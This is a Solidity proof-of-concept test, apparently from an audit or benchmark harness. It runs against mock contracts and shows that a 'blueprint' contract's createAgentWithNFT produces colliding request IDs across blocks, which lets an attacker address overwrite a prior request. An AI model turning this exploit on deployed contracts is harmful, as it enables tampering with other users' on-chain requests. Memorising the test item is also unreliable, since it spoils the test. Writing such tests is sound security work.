// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L05_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal attacker = address(0xBEEF);

    function _setupNft() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupNft();

        bytes32 pid = projectId;
        string memory prop = "base64Proposal";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createAgentWithNFT(pid, prop, address(0), "url1", 1);

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 1);

        bool secondOk;
        bytes32 req2;
        try blueprint.createAgentWithNFT(pid, prop, address(0), "url2", 2) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second request reverted; no overwrite possible");
        assertEq(req1, req2, "request IDs did not collide across blocks");
    }
}
